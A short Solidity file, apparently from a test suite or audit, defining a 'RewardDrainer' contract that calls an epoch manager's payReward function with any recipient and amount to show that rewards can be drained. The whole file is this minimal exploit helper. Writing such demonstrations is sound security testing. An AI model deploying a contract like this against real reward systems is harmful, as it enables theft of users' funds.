// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface IEpochManager {
    function payReward(address user, uint256 amount) external;
}

/**
 * @title RewardDrainer
 * @notice Test-only contract to demonstrate arbitrary reward draining.
 */
contract RewardDrainer {
    function drain(address epochManager, address to, uint256 amount) external {
        IEpochManager(epochManager).payReward(to, amount);
    }
}
